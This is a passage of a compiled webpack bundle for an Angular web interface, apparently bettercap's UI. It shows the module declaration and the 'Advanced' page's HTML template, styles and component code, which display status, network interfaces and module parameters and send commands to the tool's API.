                _components_unbash_pipe__WEBPACK_IMPORTED_MODULE_30__["UnbashPipe"],
                _components_size_pipe__WEBPACK_IMPORTED_MODULE_31__["SizePipe"],
                _components_modicon_pipe__WEBPACK_IMPORTED_MODULE_32__["ModIconPipe"],
                _components_rectime_pipe__WEBPACK_IMPORTED_MODULE_33__["RecTimePipe"]
            ],
            imports: [
                _angular_platform_browser__WEBPACK_IMPORTED_MODULE_3__["BrowserModule"],
                _angular_forms__WEBPACK_IMPORTED_MODULE_4__["FormsModule"],
                _angular_forms__WEBPACK_IMPORTED_MODULE_4__["ReactiveFormsModule"],
                _angular_common_http__WEBPACK_IMPORTED_MODULE_7__["HttpClientModule"],
                _app_routing_module__WEBPACK_IMPORTED_MODULE_6__["AppRoutingModule"],
                _ng_bootstrap_ng_bootstrap__WEBPACK_IMPORTED_MODULE_8__["NgbModule"],
                _angular_platform_browser_animations__WEBPACK_IMPORTED_MODULE_9__["BrowserAnimationsModule"],
                ngx_toastr__WEBPACK_IMPORTED_MODULE_10__["ToastrModule"].forRoot({
                    preventDuplicates: true,
                    maxOpened: 5,
                    countDuplicates: true
                }),
                ngx_highlightjs__WEBPACK_IMPORTED_MODULE_1__["HighlightModule"].forRoot({
                    languages: hljsLanguages
                })
            ],
            entryComponents: [_components_event_event_component__WEBPACK_IMPORTED_MODULE_15__["EventComponent"]],
            providers: [],
            bootstrap: [_app_component__WEBPACK_IMPORTED_MODULE_11__["AppComponent"]]
        })
    ], AppModule);
    return AppModule;
}());



/***/ }),

/***/ "./src/app/components/advanced/advanced.component.html":
/*!*************************************************************!*\
  !*** ./src/app/components/advanced/advanced.component.html ***!
  \*************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"row\">\r\n  <div class=\"col-2 mod-nav\">\r\n    <div class=\"nav flex-column nav-pills\" id=\"v-pills-tab\" role=\"tablist\" aria-orientation=\"vertical\">\r\n      <a \r\n         (click)=\"curMod = 0; successMessage = '';\"\r\n         class=\"nav-link\" [class.active]=\"curMod === 0\">\r\n          <i class=\"fas fa-cog\" style=\"margin-right: 5px\"></i>\r\n          Main\r\n      </a>\r\n\r\n      <a \r\n         (click)=\"curMod = 1; successMessage = '';\"\r\n         class=\"nav-link\" [class.active]=\"curMod === 1\">\r\n          <i class=\"fas fa-ethernet\" style=\"margin-right: 5px\"></i>\r\n          Network\r\n      </a>\r\n\r\n      <a \r\n         *ngFor=\"let mod of modules | search: omnibar.query\" \r\n         (click)=\"curMod = mod; successMessage = '';\"\r\n         href=\"#/advanced/{{ mod.name }}\"\r\n         class=\"nav-link\" [class.active]=\"curMod && curMod.name == mod.name\" [class.text-muted]=\"!mod.running\">\r\n        <i class=\"fas fa-{{ mod.name | modicon }}\" style=\"margin-right: 5px\"></i>\r\n        {{ mod.name }}\r\n        <i *ngIf=\"api.settings.isPinned(mod.name)\" class=\"fas fa-thumbtack float-right shadow\" style=\"transform: rotate(45deg); font-size: .7rem\"></i>\r\n      </a>\r\n\r\n    </div>\r\n  </div>\r\n  <div class=\"col-10 mod-content\">\r\n\r\n    <div *ngIf=\"curMod === 0\" class=\"container-fluid shadow-sm\">\r\n\r\n      <div class=\"row\">\r\n        <div class=\"col-12\">\r\n          <h4>Status</h4>\r\n\r\n          <table class=\"table table-dark table-sm\">\r\n            <tbody>\r\n              <tr>\r\n                <th>UI Version</th>\r\n                <td>\r\n                  {{ environment.version }}\r\n                  <span class=\"text-muted\">\r\n                    requires API {{ environment.requires }}\r\n                  </span>\r\n                </td>\r\n              </tr>\r\n              <tr>\r\n                <th>Connected To</th>\r\n                <td>\r\n                  {{ api.settings.URL() }}\r\n                  <span class=\"text-muted\">\r\n                    polled every {{ api.settings.interval }}ms with a ping of {{ api.ping }}ms\r\n                    <strong *ngIf=\"api.paused\">\r\n                      (paused)\r\n                    </strong>\r\n                  </span>\r\n                </td>\r\n              </tr>\r\n              <tr>\r\n                <th>API Version</th>\r\n                <td>\r\n                  {{ api.session.version }} \r\n                  <span class=\"text-muted\">\r\n                    compiled with {{ api.session.goversion }} for {{ api.session.os }} {{ api.session.arch }}\r\n                  </span>\r\n                </td>\r\n              </tr>\r\n\r\n              <tr>\r\n                <th>CPU</th>\r\n                <td>Using {{ api.session.resources.max_cpus }} of {{ api.session.resources.cpus }} logical CPUs \r\n                  <span class=\"text-muted\">({{ api.session.resources.goroutines }} goroutines)</span>\r\n                </td>\r\n              </tr>\r\n              <tr>\r\n                <th>MEM</th>\r\n                <td>\r\n                  Heap: {{ api.session.resources.alloc | size }} Sys: {{ api.session.resources.sys | size }} \r\n                  <span class=\"text-muted\">\r\n                    gc cycles: {{ api.session.resources.gcs }}\r\n                  </span>\r\n                </td>\r\n              </tr>\r\n\r\n            </tbody>\r\n          </table>\r\n        </div>\r\n      </div>\r\n\r\n      <div class=\"row\">\r\n        <div class=\"col-12\">\r\n          <h4>Options</h4>\r\n\r\n          <table class=\"table table-dark table-sm\">\r\n            <tbody>\r\n              <tr *ngFor=\"let arg of session.options | keyvalue | search: omnibar.query\">\r\n                <th width=\"1%\">{{ arg.key }}</th>\r\n                <td> \r\n                  <div class=\"input-group\">\r\n                    <input \r\n                       type=\"text\" \r\n                       class=\"form-control form-control-sm param-input\" \r\n                       name=\"{{ arg.key }}\" \r\n                       id=\"{{ arg.key }}\" \r\n                       [(ngModel)]=\"arg.value\" readonly/>\r\n                  </div>\r\n                </td>\r\n              </tr>\r\n            </tbody>\r\n          </table>\r\n        </div>\r\n      </div>\r\n\r\n      <div class=\"row\">\r\n        <div class=\"col-12\">\r\n          <h4>Variables</h4>\r\n\r\n          <table class=\"table table-dark table-sm\">\r\n            <tbody>\r\n              <tr *ngFor=\"let val of session.env.data | keyvalue | search: omnibar.query\">\r\n                <th width=\"1%\">{{ val.key }}</th>\r\n                <td> \r\n                  <div class=\"input-group\">\r\n                    <input \r\n                       type=\"text\" \r\n                       class=\"form-control form-control-sm param-input\" \r\n                       name=\"{{ val.key }}\" \r\n                       id=\"{{ val.key }}\" \r\n                       [(ngModel)]=\"val.value\" readonly/>\r\n                  </div>\r\n                </td>\r\n              </tr>\r\n            </tbody>\r\n          </table>\r\n        </div>\r\n      </div>\r\n\r\n    </div>\r\n\r\n    <div *ngIf=\"curMod === 1\" class=\"container-fluid shadow-sm\">\r\n\r\n      <div class=\"row\">\r\n        <div class=\"col-12\">\r\n          <h4>Interfaces</h4>\r\n\r\n          <table class=\"table table-sm table-dark\">\r\n            <tbody>\r\n              <ng-container *ngFor=\"let iface of api.session.interfaces | search: omnibar.query\">\r\n                <tr>\r\n                  <td width=\"1%\" class=\"nowrap\">\r\n                    <span class=\"badge badge-secondary\" style=\"margin-right: 5px\">{{ iface.name }}</span>   \r\n                    <small class=\"text-muted\">{{ iface.flags }}</small>\r\n                  </td>\r\n                  <td>\r\n                    <span *ngIf=\"iface.mac != '0'\">\r\n                      {{ iface.mac | uppercase }} \r\n                      <small class=\"text-muted\" *ngIf=\"iface.vendor\">{{ iface.vendor }}</small>\r\n                    </span>\r\n                  </td>\r\n                </tr>\r\n                <tr *ngIf=\"iface.addresses.length == 0\">\r\n                  <td colspan=\"2\" style=\"padding-left:50px\">\r\n                    <span class=\"text-muted\">not connected</span>\r\n                  </td>\r\n                </tr>\r\n                <tr *ngFor=\"let a of iface.addresses\">\r\n                  <td colspan=\"2\" style=\"padding-left:50px\">\r\n                    {{ a.address }} <small class=\"text-muted\">{{ a.type }}</small>\r\n                  </td>\r\n                </tr>\r\n              </ng-container>\r\n            </tbody>\r\n          </table>\r\n\r\n        </div>\r\n      </div>\r\n\r\n      <div class=\"row\">\r\n        <div class=\"col-12\">\r\n          <h4>Packets per Protocol</h4>\r\n\r\n          <table class=\"table table-dark table-sm\">\r\n            <tbody>\r\n              <tr *ngFor=\"let proto of session.packets.protos | keyvalue | search: omnibar.query\">\r\n                <th width=\"10%\">{{ proto.key }}</th>\r\n                <td>\r\n                  <ngb-progressbar type=\"info\" [value]=\"proto.value\" [max]=\"pktTot\">\r\n                    {{ proto.value }}\r\n                  </ngb-progressbar>\r\n                </td>\r\n              </tr>\r\n            </tbody>\r\n          </table>\r\n        </div>\r\n      </div>\r\n\r\n    </div>\r\n    \r\n\r\n\r\n    <div *ngIf=\"curMod !== 0 && curMod !== 1\" class=\"container-fluid shadow-sm\">\r\n      <div class=\"row\">\r\n        <div class=\"col-12\">\r\n          <p class=\"mod-description\">\r\n            {{ curMod.description }}\r\n          </p>\r\n          <a (click)=\"api.settings.pinToggle(curMod.name)\" \r\n             ngbTooltip=\"{{ api.settings.isPinned(curMod.name) ? 'Unpin' : 'Pin' }} this module to the navigation bar.\"\r\n             style=\"cursor:pointer;margin-right: 15px\"\r\n             >\r\n            <i class=\"fas fa-thumbtack shadow\" [ngStyle]=\"{'transform': api.settings.isPinned(curMod.name) ? 'rotate(45deg)' : ''}\"></i>\r\n          </a>\r\n          <span *ngIf=\"curMod.running\" class=\"badge badge-success\">\r\n            Running\r\n          </span> \r\n          <span *ngIf=\"!curMod.running\" class=\"badge badge-danger\">\r\n            Not running\r\n          </span> \r\n          <hr/>\r\n        </div>\r\n      </div>\r\n\r\n      <div *ngIf=\"successMessage\" class=\"row\">\r\n        <div class=\"col-12\">\r\n          <div class=\"alert alert-dismissable fade show alert-success\" role=\"alert\">\r\n            {{ successMessage }}\r\n            <button type=\"button\" class=\"close\" data-dismiss=\"alert\" aria-label=\"Close\">\r\n              <span aria-hidden=\"true\">&times;</span>\r\n            </button>\r\n          </div>\r\n        </div>\r\n      </div>\r\n\r\n      <div class=\"row\">\r\n        <div class=\"col-12\">\r\n          <h4>Commands</h4>\r\n\r\n          <p *ngIf=\"(curMod.handlers | json) == '{}'\">No commands available for this module.</p>\r\n\r\n          <div *ngFor=\"let cmd of curMod.handlers | search: omnibar.query\" class=\"form-group\">\r\n            <label>\r\n              <button class=\"btn btn-sm badge badge-pill badge-warning\" (click)=\"showCommandModal(cmd)\">\r\n                <i class=\"fas fa-play\"></i>\r\n                {{cmd.name}}\r\n              </button>\r\n            </label>\r\n            <p class=\"form-text text-muted\">{{ cmd.description }}</p>\r\n          </div> \r\n        </div>\r\n      </div>\r\n\r\n      <div class=\"row\">\r\n        <div class=\"col-12\">\r\n          <h4>Parameters</h4>\r\n\r\n          <p *ngIf=\"(curMod.parameters | json) == '{}'\">No parameters available for this module.</p>\r\n\r\n          <div *ngFor=\"let p of curMod.parameters | keyvalue | search: omnibar.query\" class=\"form-group\">\r\n            <label for=\"{{ p.key }}\">\r\n              {{p.key}}\r\n            </label>\r\n            <p class=\"form-text text-muted\">{{ p.value.description }}</p>\r\n\r\n            <div class=\"input-group\">\r\n              <input \r\n                 type=\"text\" \r\n                 class=\"form-control form-control-sm param-input\" \r\n                 name=\"{{p.key}}\" \r\n                 id=\"{{p.key}}\" \r\n                 (keyup.enter)=\"saveParam(p.value)\"\r\n                 [(ngModel)]=\"p.value.current_value\" />\r\n\r\n              <div class=\"input-group-append\">\r\n                <button class=\"btn btn-sm btn-dark\" type=\"button\" (click)=\"saveParam(p.value)\">\r\n                  <i class=\"far fa-save\"></i>\r\n                </button>\r\n              </div>\r\n            </div>\r\n\r\n          </div> \r\n        </div>\r\n      </div>\r\n    </div>\r\n\r\n  </div>\r\n</div>\r\n\r\n<div id=\"commandModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"commandModalTitle\" [ngModel]=\"curCmd\" name=\"fieldName\" ngDefaultControl>\r\n  <div class=\"modal-dialog\" role=\"document\">\r\n    <div class=\"modal-content\">\r\n      <div class=\"modal-header\">\r\n        <div class=\"modal-title\" id=\"commandModalTitle\">\r\n          <h6>{{ curCmd.name }}</h6>\r\n        </div>\r\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\r\n          <span aria-hidden=\"true\">&times;</span>\r\n        </button>\r\n      </div>\r\n      <div class=\"modal-body\">\r\n        <form (ngSubmit)=\"doRunCommand()\">\r\n          <p class=\"form-text text-muted\">\r\n            {{ curCmd.description }}\r\n          </p>\r\n          <div *ngFor=\"let token of curCmd.tokens\" class=\"form-group\">\r\n            <label for=\"tok{{ token.id }}\">{{ token.label }}</label>\r\n            <input type=\"text\" id=\"tok{{ token.id }}\" class=\"form-control param-input\" value=\"\">\r\n          </div>\r\n          <div class=\"text-right\">\r\n            <button type=\"submit\" class=\"btn btn-sm btn-warning\">\r\n              <i class=\"fas fa-play\"></i> Run\r\n            </button> \r\n          </div>\r\n        </form>\r\n      </div>\r\n    </div>\r\n  </div>\r\n</div>\r\n"

/***/ }),

/***/ "./src/app/components/advanced/advanced.component.scss":
/*!*************************************************************!*\
  !*** ./src/app/components/advanced/advanced.component.scss ***!
  \*************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "*.nav-link {\n  cursor: pointer;\n}\n\n.nav-pills .nav-link {\n  border-radius: none;\n  border: none;\n  color: #fff;\n  font-size: 15px;\n  background-color: #32383e;\n}\n\n.nav-pills .nav-link.active, .nav-pills .show > .nav-link {\n  border-radius: 0;\n  border: none;\n  color: #aaa;\n  background-color: #212529;\n}\n\n.mod-nav {\n  margin-right: 0;\n  padding-right: 0;\n}\n\np.mod-description {\n  font-size: 1rem;\n}\n\ndiv.mod-content {\n  padding-top: 12px;\n  background-color: #212529;\n  color: #fff;\n}\n\ninput.param-input {\n  background-color: #333;\n  border: 1px solid #353535;\n  color: #aaa;\n}\n\n\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbInNyYy9hcHAvY29tcG9uZW50cy9hZHZhbmNlZC9EOlxcYmV0dGVyY2FwXFxtb2R1bGVzXFx1aVxcd2ViLXNyYy9zcmNcXGFwcFxcY29tcG9uZW50c1xcYWR2YW5jZWRcXGFkdmFuY2VkLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL2FkdmFuY2VkL2FkdmFuY2VkLmNvbXBvbmVudC5zY3NzIl0sIm5hbWVzIjpbXSwibWFwcGluZ3MiOiJBQUFBO0VBQ0UsZUFBQTtBQ0NGOztBREVBO0VBQ0UsbUJBQUE7RUFDQSxZQUFBO0VBQ0EsV0FBQTtFQUNBLGVBQUE7RUFDQSx5QkFBQTtBQ0NGOztBREVBO0VBQ0UsZ0JBQUE7RUFDQSxZQUFBO0VBQ0EsV0FBQTtFQUNBLHlCQUFBO0FDQ0Y7O0FERUE7RUFDRSxlQUFBO0VBQ0EsZ0JBQUE7QUNDRjs7QURFQTtFQUNFLGVBQUE7QUNDRjs7QURFQTtFQUNFLGlCQUFBO0VBQ0EseUJBQUE7RUFDQSxXQUFBO0FDQ0Y7O0FERUE7RUFDRSxzQkFBQTtFQUNBLHlCQUFBO0VBQ0EsV0FBQTtBQ0NGIiwiZmlsZSI6InNyYy9hcHAvY29tcG9uZW50cy9hZHZhbmNlZC9hZHZhbmNlZC5jb21wb25lbnQuc2NzcyIsInNvdXJjZXNDb250ZW50IjpbIioubmF2LWxpbmsge1xyXG4gIGN1cnNvcjogcG9pbnRlcjtcclxufVxyXG5cclxuLm5hdi1waWxscyAubmF2LWxpbmsge1xyXG4gIGJvcmRlci1yYWRpdXM6IG5vbmU7XHJcbiAgYm9yZGVyOiBub25lO1xyXG4gIGNvbG9yOiAjZmZmO1xyXG4gIGZvbnQtc2l6ZTogMTVweDtcclxuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzIzODNlO1xyXG59XHJcblxyXG4ubmF2LXBpbGxzIC5uYXYtbGluay5hY3RpdmUsIC5uYXYtcGlsbHMgLnNob3cgPiAubmF2LWxpbmsge1xyXG4gIGJvcmRlci1yYWRpdXM6IDA7XHJcbiAgYm9yZGVyOiBub25lO1xyXG4gIGNvbG9yOiAjYWFhO1xyXG4gIGJhY2tncm91bmQtY29sb3I6ICMyMTI1Mjk7XHJcbn1cclxuXHJcbi5tb2QtbmF2IHtcclxuICBtYXJnaW4tcmlnaHQ6IDA7XHJcbiAgcGFkZGluZy1yaWdodDogMDtcclxufVxyXG5cclxucC5tb2QtZGVzY3JpcHRpb24ge1xyXG4gIGZvbnQtc2l6ZTogMXJlbTtcclxufVxyXG5cclxuZGl2Lm1vZC1jb250ZW50IHtcclxuICBwYWRkaW5nLXRvcDogMTJweDtcclxuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMjEyNTI5O1xyXG4gIGNvbG9yOiAjZmZmO1xyXG59XHJcblxyXG5pbnB1dC5wYXJhbS1pbnB1dCB7XHJcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMzMztcclxuICBib3JkZXI6IDFweCBzb2xpZCAjMzUzNTM1O1xyXG4gIGNvbG9yOiAjYWFhO1xyXG59XHJcbi8qIyBzb3VyY2VNYXBwaW5nVVJMPWRhdGE6YXBwbGljYXRpb24vanNvbjtiYXNlNjQsZXlKMlpYSnphVzl1SWpvekxDSnpiM1Z5WTJWeklqcGJJaTlWYzJWeWN5OWxkbWxzYzI5amEyVjBMMEpoYUdGdGRYUXZUR0ZpTDJKbGRIUmxjbU5oY0M5MWFTOXpjbU12WVhCd0wyTnZiWEJ2Ym1WdWRITXZZV1IyWVc1alpXUXZZV1IyWVc1alpXUXVZMjl0Y0c5dVpXNTBMbk5qYzNNaUxDSnpjbU12WVhCd0wyTnZiWEJ2Ym1WdWRITXZZV1IyWVc1alpXUXZZV1IyWVc1alpXUXVZMjl0Y0c5dVpXNTBMbk5qYzNNaVhTd2libUZ0WlhNaU9sdGRMQ0p0WVhCd2FXNW5jeUk2SWtGQlFVRTdSVUZEU1N4bFFVRkJPMEZEUTBvN08wRkVSVUU3UlVGRFNTeHRRa0ZCUVR0RlFVTkJMRmxCUVVFN1JVRkRRU3hYUVVGQk8wVkJRMEVzWlVGQlFUdEZRVU5CTEhsQ1FVRkJPMEZEUTBvN08wRkVSVUU3UlVGRFNTeG5Ra0ZCUVR0RlFVTkJMRmxCUVVFN1JVRkRRU3hYUVVGQk8wVkJRMEVzZVVKQlFVRTdRVU5EU2pzN1FVUkhRVHRGUVVOSkxHVkJRVUU3UlVGRFFTeG5Ra0ZCUVR0QlEwRktPenRCUkVkQk8wVkJRMGtzWlVGQlFUdEJRMEZLT3p0QlJFZEJPMFZCUTBrc2FVSkJRVUU3UlVGRFFTeDVRa0ZCUVR0RlFVTkJMRmRCUVVFN1FVTkJTanM3UVVSSFFUdEZRVU5KTEhOQ1FVRkJPMFZCUTBFc2VVSkJRVUU3UlVGRFFTeFhRVUZCTzBGRFFVb2lMQ0ptYVd4bElqb2ljM0pqTDJGd2NDOWpiMjF3YjI1bGJuUnpMMkZrZG1GdVkyVmtMMkZrZG1GdVkyVmtMbU52YlhCdmJtVnVkQzV6WTNOeklpd2ljMjkxY21ObGMwTnZiblJsYm5RaU9sc2lLaTV1WVhZdGJHbHVheUI3WEc0Z0lDQWdZM1Z5YzI5eU9pQndiMmx1ZEdWeU8xeHVmVnh1WEc0dWJtRjJMWEJwYkd4eklDNXVZWFl0YkdsdWF5QjdYRzRnSUNBZ1ltOXlaR1Z5TFhKaFpHbDFjem9nYm05dVpUdGNiaUFnSUNCaWIzSmtaWEk2SUc1dmJtVTdYRzRnSUNBZ1kyOXNiM0k2SUNObVptWTdYRzRnSUNBZ1ptOXVkQzF6YVhwbE9pQXhOWEI0TzF4dUlDQWdJR0poWTJ0bmNtOTFibVF0WTI5c2IzSTZJQ016TWpNNE0yVTdYRzU5WEc1Y2JpNXVZWFl0Y0dsc2JITWdMbTVoZGkxc2FXNXJMbUZqZEdsMlpTd2dMbTVoZGkxd2FXeHNjeUF1YzJodmR6NHVibUYyTFd4cGJtc2dlMXh1SUNBZ0lHSnZjbVJsY2kxeVlXUnBkWE02SURBN1hHNGdJQ0FnWW05eVpHVnlPaUJ1YjI1bE8xeHVJQ0FnSUdOdmJHOXlPaUFqWVdGaE8xeHVJQ0FnSUdKaFkydG5jbTkxYm1RdFkyOXNiM0k2SUNNeU1USTFNams3WEc1OVhHNWNibHh1TG0xdlpDMXVZWFlnZTF4dUlDQWdJRzFoY21kcGJpMXlhV2RvZERvZ01EdGNiaUFnSUNCd1lXUmthVzVuTFhKcFoyaDBPaUF3TzF4dWZWeHVYRzV3TG0xdlpDMWtaWE5qY21sd2RHbHZiaUI3WEc0Z0lDQWdabTl1ZEMxemFYcGxPaUF4Y21WdE8xeHVmVnh1WEc1a2FYWXViVzlrTFdOdmJuUmxiblFnZTF4dUlDQWdJSEJoWkdScGJtY3RkRzl3T2lBeE1uQjRPMXh1SUNBZ0lHSmhZMnRuY205MWJtUXRZMjlzYjNJNklDTXlNVEkxTWprN1hHNGdJQ0FnWTI5c2IzSTZJQ05tWm1ZN1hHNTlYRzVjYm1sdWNIVjBMbkJoY21GdExXbHVjSFYwSUh0Y2JpQWdJQ0JpWVdOclozSnZkVzVrTFdOdmJHOXlPaU16TXpNN0lGeHVJQ0FnSUdKdmNtUmxjam9nTVhCNElITnZiR2xrSUNNek5UTTFNelU3SUZ4dUlDQWdJR052Ykc5eU9pQWpZV0ZoTzF4dWZWeHVJaXdpS2k1dVlYWXRiR2x1YXlCN1hHNGdJR04xY25OdmNqb2djRzlwYm5SbGNqdGNibjFjYmx4dUxtNWhkaTF3YVd4c2N5QXVibUYyTFd4cGJtc2dlMXh1SUNCaWIzSmtaWEl0Y21Ga2FYVnpPaUJ1YjI1bE8xeHVJQ0JpYjNKa1pYSTZJRzV2Ym1VN1hHNGdJR052Ykc5eU9pQWpabVptTzF4dUlDQm1iMjUwTFhOcGVtVTZJREUxY0hnN1hHNGdJR0poWTJ0bmNtOTFibVF0WTI5c2IzSTZJQ016TWpNNE0yVTdYRzU5WEc1Y2JpNXVZWFl0Y0dsc2JITWdMbTVoZGkxc2FXNXJMbUZqZEdsMlpTd2dMbTVoZGkxd2FXeHNjeUF1YzJodmR5QStJQzV1WVhZdGJHbHVheUI3WEc0Z0lHSnZjbVJsY2kxeVlXUnBkWE02SURBN1hHNGdJR0p2Y21SbGNqb2dibTl1WlR0Y2JpQWdZMjlzYjNJNklDTmhZV0U3WEc0Z0lHSmhZMnRuY205MWJtUXRZMjlzYjNJNklDTXlNVEkxTWprN1hHNTlYRzVjYmk1dGIyUXRibUYySUh0Y2JpQWdiV0Z5WjJsdUxYSnBaMmgwT2lBd08xeHVJQ0J3WVdSa2FXNW5MWEpwWjJoME9pQXdPMXh1ZlZ4dVhHNXdMbTF2WkMxa1pYTmpjbWx3ZEdsdmJpQjdYRzRnSUdadmJuUXRjMmw2WlRvZ01YSmxiVHRjYm4xY2JseHVaR2wyTG0xdlpDMWpiMjUwWlc1MElIdGNiaUFnY0dGa1pHbHVaeTEwYjNBNklERXljSGc3WEc0Z0lHSmhZMnRuY205MWJtUXRZMjlzYjNJNklDTXlNVEkxTWprN1hHNGdJR052Ykc5eU9pQWpabVptTzF4dWZWeHVYRzVwYm5CMWRDNXdZWEpoYlMxcGJuQjFkQ0I3WEc0Z0lHSmhZMnRuY205MWJtUXRZMjlzYjNJNklDTXpNek03WEc0Z0lHSnZjbVJsY2pvZ01YQjRJSE52Ykdsa0lDTXpOVE0xTXpVN1hHNGdJR052Ykc5eU9pQWpZV0ZoTzF4dWZTSmRmUT09ICovIiwiKi5uYXYtbGluayB7XG4gIGN1cnNvcjogcG9pbnRlcjtcbn1cblxuLm5hdi1waWxscyAubmF2LWxpbmsge1xuICBib3JkZXItcmFkaXVzOiBub25lO1xuICBib3JkZXI6IG5vbmU7XG4gIGNvbG9yOiAjZmZmO1xuICBmb250LXNpemU6IDE1cHg7XG4gIGJhY2tncm91bmQtY29sb3I6ICMzMjM4M2U7XG59XG5cbi5uYXYtcGlsbHMgLm5hdi1saW5rLmFjdGl2ZSwgLm5hdi1waWxscyAuc2hvdyA+IC5uYXYtbGluayB7XG4gIGJvcmRlci1yYWRpdXM6IDA7XG4gIGJvcmRlcjogbm9uZTtcbiAgY29sb3I6ICNhYWE7XG4gIGJhY2tncm91bmQtY29sb3I6ICMyMTI1Mjk7XG59XG5cbi5tb2QtbmF2IHtcbiAgbWFyZ2luLXJpZ2h0OiAwO1xuICBwYWRkaW5nLXJpZ2h0OiAwO1xufVxuXG5wLm1vZC1kZXNjcmlwdGlvbiB7XG4gIGZvbnQtc2l6ZTogMXJlbTtcbn1cblxuZGl2Lm1vZC1jb250ZW50IHtcbiAgcGFkZGluZy10b3A6IDEycHg7XG4gIGJhY2tncm91bmQtY29sb3I6ICMyMTI1Mjk7XG4gIGNvbG9yOiAjZmZmO1xufVxuXG5pbnB1dC5wYXJhbS1pbnB1dCB7XG4gIGJhY2tncm91bmQtY29sb3I6ICMzMzM7XG4gIGJvcmRlcjogMXB4IHNvbGlkICMzNTM1MzU7XG4gIGNvbG9yOiAjYWFhO1xufVxuXG4iXX0= */"

/***/ }),

/***/ "./src/app/components/advanced/advanced.component.ts":
/*!***********************************************************!*\
  !*** ./src/app/components/advanced/advanced.component.ts ***!
  \***********************************************************/
/*! exports provided: AdvancedComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "AdvancedComponent", function() { return AdvancedComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _angular_router__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! @angular/router */ "./node_modules/@angular/router/fesm5/router.js");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");
/* harmony import */ var _environments_environment__WEBPACK_IMPORTED_MODULE_6__ = __webpack_require__(/*! ../../../environments/environment */ "./src/environments/environment.ts");







var AdvancedComponent = /** @class */ (function () {
    function AdvancedComponent(api, sortService, route, omnibar) {
        this.api = api;
        this.sortService = sortService;
        this.route = route;
        this.omnibar = omnibar;
        this.modules = [];
        this.environment = _environments_environment__WEBPACK_IMPORTED_MODULE_6__["environment"];
        this.successMessage = '';
        this.curTab = 0;
        this.curMod = 0;
        this.curCmd = {
            name: '',
            description: '',
            parser: '',
            tokens: []
        };
        this.pktTot = 0;
        this.update(this.api.session);
    }
    AdvancedComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.route.paramMap.subscribe(function (params) {
            _this.curMod = _this.api.module(params.get("module")) || _this.curMod;
        });
        var modname = this.route.snapshot.paramMap.get("module");
        if (modname) {
            this.curMod = this.api.module(modname) || this.curMod;
        }
        this.api.onNewData.subscribe(function (session) {
            _this.update(session);
        });
    };
    AdvancedComponent.prototype.ngOnDestroy = function () {
    };
    AdvancedComponent.prototype.saveParam = function (param) {
        this.successMessage = '';
        var val = param.current_value;
        if (param.validator != "") {
            var validator = new RegExp(param.validator);
            if (validator.test(val) == false) {
                this.api.onCommandError.emit({
                    error: "Value " + val +
                        " is not valid for parameter '" + param.name +
                        "' (validator: '" + param.validator + "')"
                });
                return;
            }
        }
        if (val == "") {
            val = '""';
        }
        this.api.cmd("set " + param.name + " " + val);
        this.successMessage = "Parameter " + param.name + " successfully updated.";
    };
    AdvancedComponent.prototype.showCommandModal = function (cmd) {
        /*
         * Command handlers can be in the form of:
         *
         * cmd.name on
         *
         * in which case we can just go ahead and run it, or:
         *
         * cmd.name PARAM OPTIONAL?
         *
         * in which case we need input from the user.
         */
        this.curCmd = cmd;
        this.curCmd.tokens = cmd.name
            .replace(', ', ',') // make lists a single item
            .split(' ') // split by space
            .filter(function (token) { return (token == token.toUpperCase()); }) // only select the uppercase tokens
            .map(function (token) { return ({
            // replace stuff that can be bad for html attributes
            label: token.replace(/[^A-Z0-9_,]+/g, " ").trim(),
            id: token.replace(/[\W_]+/g, ""),
        }); });
        if (this.curCmd.tokens.length == 0) {
            this.api.cmd(this.curCmd.name);
        }
        else {
            $('#commandModal').modal('show');
        }
    };
    AdvancedComponent.prototype.doRunCommand = function () {
        var compiled = this.curCmd.name.split(' ')[0];
        var tokens = this.curCmd.tokens;
        for (var i = 0; i < tokens.length; i++) {
            var val = $('#tok' + tokens[i].id).val();
            compiled += ' ' + (val == "" ? '""' : val);
        }
        $('#commandModal').modal('hide');
        this.api.cmd(compiled);
    };
    AdvancedComponent.prototype.update = function (session) {
        if (this.curMod !== 0 && this.curMod !== 1) {
            this.curMod.running = this.api.module(this.curMod.name).running;
        }
        this.sortService.sort(session.modules, {
            field: 'name',
            direction: 'desc',
            type: ''
        });
        this.pktTot = 0;
        for (var proto in session.packets.Protos) {
            this.pktTot += session.packets.Protos[proto];
        }
        this.session = session;
        this.modules = session.modules;
    };
    AdvancedComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-advanced',
            template: __webpack_require__(/*! ./advanced.component.html */ "./src/app/components/advanced/advanced.component.html"),
            styles: [__webpack_require__(/*! ./advanced.component.scss */ "./src/app/components/advanced/advanced.component.scss")]
        }),
